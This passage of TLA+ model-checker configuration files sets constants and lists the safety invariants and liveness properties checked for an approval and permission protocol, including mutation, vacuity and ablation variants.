  RecheckAfterWait = TRUE
  GoIsNotAllow = TRUE
  HelperTimer = TRUE

INVARIANTS NoGoForward
```

#### `W1bReach-mut.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NSlots = 1
  MaxV = 2
  MaxFaults = 1
  ClsMax = 1
  OnNoOpinion = "hold"
  RecheckAfterWait = TRUE
  GoIsNotAllow = TRUE
  HelperTimer = TRUE
  HRecvPrecaution <- MutHRecvPrec
INVARIANTS NoGoForward
```

#### `W1aReal.cfg`

```
SPECIFICATION Spec
CONSTANTS
  Bodies = {"b1", "b2"}
  NSlots = 2
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  NoOrder = TRUE
  RecheckAtRelease = TRUE
  MatchBody = TRUE
  SpendOnce = TRUE
  AnswerFence = TRUE
  DurableSpent = TRUE
  AckOnSpend = TRUE
  ProposalInert = TRUE
  MonotoneApply = TRUE
  StampByHelper = TRUE

INVARIANTS TypeOK DenyAlwaysWins ApprovalBindsExactBody YesSpentOnce YesSeesItsRules ProposedRuleInert RuleDecisionRecordedWithVersion RuleOrderNeverMatters NewRuleNeverOverrides
PROPERTIES EveryHoldEnds YesNeverLost RulesConverge RulesNeverGoBack
```

#### `W1aVacuity.cfg`

```
SPECIFICATION Spec
CONSTANTS
  Bodies = {"b1", "b2"}
  NSlots = 2
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  NoOrder = TRUE
  RecheckAtRelease = TRUE
  MatchBody = TRUE
  SpendOnce = TRUE
  AnswerFence = TRUE
  DurableSpent = TRUE
  AckOnSpend = TRUE
  ProposalInert = TRUE
  MonotoneApply = TRUE
  StampByHelper = TRUE
  GuestSend <- MutGuestSend
  HRecvAns <- MutHRecvAns
INVARIANTS TypeOK DenyAlwaysWins ApprovalBindsExactBody YesSpentOnce YesSeesItsRules ProposedRuleInert RuleDecisionRecordedWithVersion RuleOrderNeverMatters NewRuleNeverOverrides
PROPERTIES EveryHoldEnds YesNeverLost RulesConverge RulesNeverGoBack
```

#### `W1aProg-real.cfg`

```
SPECIFICATION SpecProg
CONSTANTS
  Bodies = {"b1", "b2"}
  NSlots = 2
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  NoOrder = TRUE
  RecheckAtRelease = TRUE
  MatchBody = TRUE
  SpendOnce = TRUE
  AnswerFence = TRUE
  DurableSpent = TRUE
  AckOnSpend = TRUE
  ProposalInert = TRUE
  MonotoneApply = TRUE
  StampByHelper = TRUE

INVARIANTS TypeOK
PROPERTIES YesReleasesHeld
```

#### `W1aProg-mut.cfg`

```
SPECIFICATION SpecProg
CONSTANTS
  Bodies = {"b1", "b2"}
  NSlots = 2
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  NoOrder = TRUE
  RecheckAtRelease = TRUE
  MatchBody = TRUE
  SpendOnce = TRUE
  AnswerFence = TRUE
  DurableSpent = TRUE
  AckOnSpend = TRUE
  ProposalInert = TRUE
  MonotoneApply = TRUE
  StampByHelper = TRUE
  GuestSend <- MutGuestSend
  HRecvAns <- MutHRecvAns
INVARIANTS TypeOK
PROPERTIES YesReleasesHeld
```

#### `W1aProg1-real.cfg`

```
SPECIFICATION SpecProg
CONSTANTS
  Bodies = {"b1", "b2"}
  NSlots = 1
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  NoOrder = TRUE
  RecheckAtRelease = TRUE
  MatchBody = TRUE
  SpendOnce = TRUE
  AnswerFence = TRUE
  DurableSpent = TRUE
  AckOnSpend = TRUE
  ProposalInert = TRUE
  MonotoneApply = TRUE
  StampByHelper = TRUE

INVARIANTS TypeOK
PROPERTIES YesReleasesHeld
```

#### `W1aProg1-mut.cfg`

```
SPECIFICATION SpecProg
CONSTANTS
  Bodies = {"b1", "b2"}
  NSlots = 1
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  NoOrder = TRUE
  RecheckAtRelease = TRUE
  MatchBody = TRUE
  SpendOnce = TRUE
  AnswerFence = TRUE
  DurableSpent = TRUE
  AckOnSpend = TRUE
  ProposalInert = TRUE
  MonotoneApply = TRUE
  StampByHelper = TRUE
  GuestSend <- MutGuestSend
  HRecvAns <- MutHRecvAns
INVARIANTS TypeOK
PROPERTIES YesReleasesHeld
```

#### `W1aReach-real.cfg`

```
SPECIFICATION Spec
CONSTANTS
  Bodies = {"b1", "b2"}
  NSlots = 2
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  NoOrder = TRUE
  RecheckAtRelease = TRUE
  MatchBody = TRUE
  SpendOnce = TRUE
  AnswerFence = TRUE
  DurableSpent = TRUE
  AckOnSpend = TRUE
  ProposalInert = TRUE
  MonotoneApply = TRUE
  StampByHelper = TRUE

INVARIANTS NoYesForward
```

#### `W1aReach-mut.cfg`

```
SPECIFICATION Spec
CONSTANTS
  Bodies = {"b1", "b2"}
  NSlots = 2
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  NoOrder = TRUE
  RecheckAtRelease = TRUE
  MatchBody = TRUE
  SpendOnce = TRUE
  AnswerFence = TRUE
  DurableSpent = TRUE
  AckOnSpend = TRUE
  ProposalInert = TRUE
  MonotoneApply = TRUE
  StampByHelper = TRUE
  GuestSend <- MutGuestSend
  HRecvAns <- MutHRecvAns
INVARIANTS NoYesForward
```

#### `W1a2Fault.cfg`

```
SPECIFICATION Spec
CONSTANTS
  Bodies = {"b1", "b2"}
  NSlots = 2
  MaxV = 2
  NAsks = 1
  MaxFaults = 2
  NoOrder = TRUE
  RecheckAtRelease = TRUE
  MatchBody = TRUE
  SpendOnce = TRUE
  AnswerFence = TRUE
  DurableSpent = TRUE
  AckOnSpend = TRUE
  ProposalInert = TRUE
  MonotoneApply = TRUE
  StampByHelper = TRUE

INVARIANTS TypeOK DenyAlwaysWins ApprovalBindsExactBody YesSpentOnce YesSeesItsRules ProposedRuleInert RuleDecisionRecordedWithVersion RuleOrderNeverMatters NewRuleNeverOverrides
PROPERTIES EveryHoldEnds YesNeverLost RulesConverge RulesNeverGoBack
```

#### `W2Real.cfg`

```
SPECIFICATION Spec
CONSTANTS
  MaxEpoch = 3
  XBudget = 2
  ExtBudget = 1
  MaxFaults = 1
  ImportInert = TRUE
  CatalogOnly = TRUE
  EpochFence = TRUE
  WakeBound = TRUE
  FilterOwn = TRUE
  FilterEngine = TRUE
  SourceFixesIs = TRUE

INVARIANTS TypeOK ImportingChangesNothing NoToolGrantsOrDestroys OnlyNamedTools ActsOnlyWhenWoken OpinionApartFromFacts WakeStormBounded
PROPERTIES WakesSettle
```

#### `W2Vacuity.cfg`

```
SPECIFICATION Spec
CONSTANTS
  MaxEpoch = 3
  XBudget = 2
  ExtBudget = 1
  MaxFaults = 1
  ImportInert = TRUE
  CatalogOnly = TRUE
  EpochFence = TRUE
  WakeBound = TRUE
  FilterOwn = TRUE
  FilterEngine = TRUE
  SourceFixesIs = TRUE
  Execute <- MutExecute
INVARIANTS TypeOK ImportingChangesNothing NoToolGrantsOrDestroys OnlyNamedTools ActsOnlyWhenWoken OpinionApartFromFacts WakeStormBounded
PROPERTIES WakesSettle
```

#### `W2MutAdmit.cfg`

```
SPECIFICATION Spec
CONSTANTS
  MaxEpoch = 3
  XBudget = 2
  ExtBudget = 1
  MaxFaults = 1
  ImportInert = TRUE
  CatalogOnly = TRUE
  EpochFence = TRUE
  WakeBound = TRUE
  FilterOwn = TRUE
  FilterEngine = TRUE
  SourceFixesIs = TRUE
  Admit <- MutAdmitAll

INVARIANTS TypeOK ImportingChangesNothing NoToolGrantsOrDestroys OnlyNamedTools ActsOnlyWhenWoken OpinionApartFromFacts WakeStormBounded
PROPERTIES WakesSettle
```

#### `W2Prog-real.cfg`

```
SPECIFICATION Spec
CONSTANTS
  MaxEpoch = 2
  XBudget = 1
  ExtBudget = 1
  MaxFaults = 1
  ImportInert = TRUE
  CatalogOnly = TRUE
  EpochFence = TRUE
  WakeBound = TRUE
  FilterOwn = TRUE
  FilterEngine = TRUE
  SourceFixesIs = TRUE

INVARIANTS TypeOK
PROPERTIES ExecProgress
```

#### `W2Prog-mut.cfg`

```
SPECIFICATION Spec
CONSTANTS
  MaxEpoch = 2
  XBudget = 1
  ExtBudget = 1
  MaxFaults = 1
  ImportInert = TRUE
  CatalogOnly = TRUE
  EpochFence = TRUE
  WakeBound = TRUE
  FilterOwn = TRUE
  FilterEngine = TRUE
  SourceFixesIs = TRUE
  Execute <- MutExecute
INVARIANTS TypeOK
PROPERTIES ExecProgress
```

#### `W2Reach-real.cfg`

```
SPECIFICATION Spec
CONSTANTS
  MaxEpoch = 3
  XBudget = 2
  ExtBudget = 1
  MaxFaults = 1
  ImportInert = TRUE
  CatalogOnly = TRUE
  EpochFence = TRUE
  WakeBound = TRUE
  FilterOwn = TRUE
  FilterEngine = TRUE
  SourceFixesIs = TRUE

INVARIANTS NoExec
```

#### `W2Reach-mut.cfg`

```
SPECIFICATION Spec
CONSTANTS
  MaxEpoch = 3
  XBudget = 2
  ExtBudget = 1
  MaxFaults = 1
  ImportInert = TRUE
  CatalogOnly = TRUE
  EpochFence = TRUE
  WakeBound = TRUE
  FilterOwn = TRUE
  FilterEngine = TRUE
  SourceFixesIs = TRUE
  Execute <- MutExecute
INVARIANTS NoExec
```

#### `SeamFinal-TRUE.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 2
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  InitPrec = TRUE
  PrecFence = TRUE
  TokenAfterPrecaution = TRUE
  NextCopyConsumes = TRUE
  HonestLabel = TRUE
INVARIANTS TypeOK DenyAlwaysWins PrecautionGrantsNothing NoFailOpen YesSpentOnce YesSeesItsRules OpinionFromPrecautionInForce LateYesNextCopyOnly NeverAskedAgainAfterYes RecordNamesOpinion
PROPERTIES EveryWaitEnds RulesConverge
```

#### `SeamFinal-FALSE.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 2
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  InitPrec = FALSE
  PrecFence = TRUE
  TokenAfterPrecaution = TRUE
  NextCopyConsumes = TRUE
  HonestLabel = TRUE
INVARIANTS TypeOK DenyAlwaysWins PrecautionGrantsNothing NoFailOpen YesSpentOnce YesSeesItsRules OpinionFromPrecautionInForce LateYesNextCopyOnly NeverAskedAgainAfterYes RecordNamesOpinion
PROPERTIES EveryWaitEnds RulesConverge
```

#### `SeamWide-rules0.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 3
  MaxV = 3
  NAsks = 1
  MaxFaults = 0
  InitPrec = FALSE
  PrecFence = TRUE
  TokenAfterPrecaution = TRUE
  NextCopyConsumes = TRUE
  HonestLabel = TRUE
INVARIANTS TypeOK DenyAlwaysWins PrecautionGrantsNothing NoFailOpen YesSpentOnce YesSeesItsRules OpinionFromPrecautionInForce LateYesNextCopyOnly NeverAskedAgainAfterYes RecordNamesOpinion
```

#### `SeamWide-prec0.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 3
  MaxV = 2
  NAsks = 1
  MaxFaults = 0
  InitPrec = TRUE
  PrecFence = TRUE
  TokenAfterPrecaution = TRUE
  NextCopyConsumes = TRUE
  HonestLabel = TRUE
INVARIANTS TypeOK DenyAlwaysWins PrecautionGrantsNothing NoFailOpen YesSpentOnce YesSeesItsRules OpinionFromPrecautionInForce LateYesNextCopyOnly NeverAskedAgainAfterYes RecordNamesOpinion
```

#### `SeamWide-rules.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 3
  MaxV = 3
  NAsks = 1
  MaxFaults = 1
  InitPrec = FALSE
  PrecFence = TRUE
  TokenAfterPrecaution = TRUE
  NextCopyConsumes = TRUE
  HonestLabel = TRUE
INVARIANTS TypeOK DenyAlwaysWins PrecautionGrantsNothing NoFailOpen YesSpentOnce YesSeesItsRules OpinionFromPrecautionInForce LateYesNextCopyOnly NeverAskedAgainAfterYes RecordNamesOpinion
```

#### `SeamW4E-safe-TRUE.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 2
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  InitPrec = TRUE
  PrecFence = FALSE
  TokenAfterPrecaution = FALSE
  NextCopyConsumes = FALSE
  HonestLabel = FALSE
INVARIANTS TypeOK DenyAlwaysWins PrecautionGrantsNothing NoFailOpen YesSpentOnce YesSeesItsRules
```

#### `SeamW4E-safe-FALSE.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 2
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  InitPrec = FALSE
  PrecFence = FALSE
  TokenAfterPrecaution = FALSE
  NextCopyConsumes = FALSE
  HonestLabel = FALSE
INVARIANTS TypeOK DenyAlwaysWins PrecautionGrantsNothing NoFailOpen YesSpentOnce YesSeesItsRules
```

#### `SeamW4E-label.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 1
  MaxV = 2
  NAsks = 1
  MaxFaults = 0
  InitPrec = TRUE
  PrecFence = FALSE
  TokenAfterPrecaution = FALSE
  NextCopyConsumes = FALSE
  HonestLabel = FALSE
INVARIANTS RecordNamesOpinion
```

#### `SeamW4E-prec.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 1
  MaxV = 3
  NAsks = 1
  MaxFaults = 0
  InitPrec = TRUE
  PrecFence = FALSE
  TokenAfterPrecaution = FALSE
  NextCopyConsumes = FALSE
  HonestLabel = FALSE
INVARIANTS OpinionFromPrecautionInForce
```

#### `SeamW4E-ask.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 2
  MaxV = 1
  NAsks = 1
  MaxFaults = 0
  InitPrec = TRUE
  PrecFence = FALSE
  TokenAfterPrecaution = FALSE
  NextCopyConsumes = FALSE
  HonestLabel = FALSE
INVARIANTS NeverAskedAgainAfterYes
```

#### `SeamW4E-next.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 3
  MaxV = 3
  NAsks = 1
  MaxFaults = 0
  InitPrec = FALSE
  PrecFence = FALSE
  TokenAfterPrecaution = FALSE
  NextCopyConsumes = FALSE
  HonestLabel = FALSE
INVARIANTS LateYesNextCopyOnly
```

#### `SeamAbl-PrecFence.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 1
  MaxV = 3
  NAsks = 1
  MaxFaults = 0
  InitPrec = TRUE
  PrecFence = FALSE
  TokenAfterPrecaution = TRUE
  NextCopyConsumes = TRUE
  HonestLabel = TRUE
INVARIANTS OpinionFromPrecautionInForce
```

#### `SeamAbl-TokenAfterPrecaution.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 2
  MaxV = 1
  NAsks = 1
  MaxFaults = 0
  InitPrec = TRUE
  PrecFence = TRUE
  TokenAfterPrecaution = FALSE
  NextCopyConsumes = TRUE
  HonestLabel = TRUE
INVARIANTS NeverAskedAgainAfterYes
```

#### `SeamAbl-NextCopyConsumes.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 3
  MaxV = 3
  NAsks = 1
  MaxFaults = 0
  InitPrec = FALSE
  PrecFence = TRUE
  TokenAfterPrecaution = TRUE
  NextCopyConsumes = FALSE
  HonestLabel = TRUE
INVARIANTS LateYesNextCopyOnly
```

#### `SeamAbl-HonestLabel.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 1
  MaxV = 2
  NAsks = 1
  MaxFaults = 0
  InitPrec = TRUE
  PrecFence = TRUE
  TokenAfterPrecaution = TRUE
  NextCopyConsumes = TRUE
  HonestLabel = FALSE
INVARIANTS RecordNamesOpinion
```

#### `SeamWit-w4e-lateyes.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 2
  MaxV = 2
  NAsks = 1
  MaxFaults = 1
  InitPrec = TRUE
  PrecFence = FALSE
  TokenAfterPrecaution = FALSE
  NextCopyConsumes = FALSE
  HonestLabel = FALSE
INVARIANTS NoLateYesUnderPrecaution
```

#### `SeamWit-hard-lateyes.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 2
  MaxV = 1
  NAsks = 1
  MaxFaults = 0
  InitPrec = TRUE
  PrecFence = TRUE
  TokenAfterPrecaution = TRUE
  NextCopyConsumes = TRUE
  HonestLabel = TRUE
INVARIANTS NoLateYesUnderPrecaution
```

#### `SeamWit-hard-go.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 1
  MaxV = 1
  NAsks = 1
  MaxFaults = 0
  InitPrec = TRUE
  PrecFence = TRUE
  TokenAfterPrecaution = TRUE
  NextCopyConsumes = TRUE
  HonestLabel = TRUE
INVARIANTS NoGoFromPrecautionInForce
```

#### `SeamWit-hard-park.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NCopies = 1
  MaxV = 1
  NAsks = 1
  MaxFaults = 0
  InitPrec = TRUE
  PrecFence = TRUE
  TokenAfterPrecaution = TRUE
  NextCopyConsumes = TRUE
  HonestLabel = TRUE
INVARIANTS NoYesThroughPark
```

#### `ForkW4E-restore.cfg`

```
SPECIFICATION Spec
CONSTANTS
  G = 2
  MaxFaults = 1
  TokDurable = FALSE
  HelperStoreOutside = FALSE
  ForkGetsNoAnswers = TRUE
INVARIANTS TypeOK OneYesOneForward
```

#### `ForkW4E-restore0.cfg`

```
SPECIFICATION Spec
CONSTANTS
  G = 2
  MaxFaults = 0
  TokDurable = TRUE
  HelperStoreOutside = FALSE
  ForkGetsNoAnswers = TRUE
INVARIANTS TypeOK OneYesOneForward
```

#### `ForkW4E-fork.cfg`

```
SPECIFICATION Spec
CONSTANTS
  G = 2
  MaxFaults = 0
  TokDurable = TRUE
  HelperStoreOutside = TRUE
  ForkGetsNoAnswers = FALSE
INVARIANTS TypeOK OneYesOneForward
```

#### `ForkFinal.cfg`

```
SPECIFICATION Spec
CONSTANTS
  G = 2
  MaxFaults = 2
  TokDurable = TRUE
  HelperStoreOutside = TRUE
  ForkGetsNoAnswers = TRUE
INVARIANTS TypeOK OneYesOneForward
PROPERTIES SpentIsConfirmed
```

#### `ForkFinalMem.cfg`

```
SPECIFICATION Spec
CONSTANTS
  G = 2
  MaxFaults = 2
  TokDurable = FALSE
  HelperStoreOutside = TRUE
  ForkGetsNoAnswers = TRUE
INVARIANTS TypeOK OneYesOneForward
PROPERTIES SpentIsConfirmed
```

#### `ForkReach.cfg`

```
SPECIFICATION Spec
CONSTANTS
  G = 2
  MaxFaults = 0
  TokDurable = TRUE
  HelperStoreOutside = TRUE
  ForkGetsNoAnswers = TRUE
INVARIANTS NoForward
```

#### `XModel.cfg`

```
SPECIFICATION Spec
CONSTANTS
  GBudget = 1
  D = 2
  Cap = 4
  WakePolicy = "w4eModel"
  PrecActs = FALSE
INVARIANTS TypeOK WakesBounded
```

#### `XWorded.cfg`

```
SPECIFICATION Spec
CONSTANTS
  GBudget = 1
  D = 2
  Cap = 4
  WakePolicy = "w4eWorded"
  PrecActs = TRUE
INVARIANTS TypeOK WakesBounded
```

#### `XWordedNoPrec.cfg`

```
SPECIFICATION Spec
CONSTANTS
  GBudget = 1
  D = 2
  Cap = 4
  WakePolicy = "w4eWorded"
  PrecActs = FALSE
INVARIANTS TypeOK WakesBounded
PROPERTIES WakesSettle
```

#### `XWordedSeq.cfg`

```
SPECIFICATION Spec
CONSTANTS
  GBudget = 1
  D = 2
  Cap = 4
  WakePolicy = "w4eWorded"
  PrecActs = FALSE
INVARIANTS NoSeqWake
```

#### `XFinal.cfg`

```
SPECIFICATION Spec
CONSTANTS
  GBudget = 1
  D = 2
  Cap = 4
  WakePolicy = "causal"
  PrecActs = TRUE
INVARIANTS TypeOK WakesBounded
PROPERTIES WakesSettle
```

#### `XFinalSeq.cfg`

```
SPECIFICATION Spec
CONSTANTS
  GBudget = 1
  D = 2
  Cap = 4
  WakePolicy = "causal"
  PrecActs = TRUE
INVARIANTS NoSeqWake
```

#### `XWide2.cfg`

```
SPECIFICATION Spec
CONSTANTS
  GBudget = 2
  D = 2
  Cap = 8
  WakePolicy = "causal"
  PrecActs = TRUE
INVARIANTS TypeOK WakesBounded
PROPERTIES WakesSettle
```

#### `XDeep3.cfg`

```
SPECIFICATION Spec
CONSTANTS
  GBudget = 1
  D = 3
  Cap = 13
  WakePolicy = "causal"
  PrecActs = TRUE
INVARIANTS TypeOK WakesBounded
PROPERTIES WakesSettle
```

#### `XDeep3Tight.cfg`

```
SPECIFICATION Spec
CONSTANTS
  GBudget = 1
  D = 3
  Cap = 12
  WakePolicy = "causal"
  PrecActs = TRUE
INVARIANTS WakesBounded
```
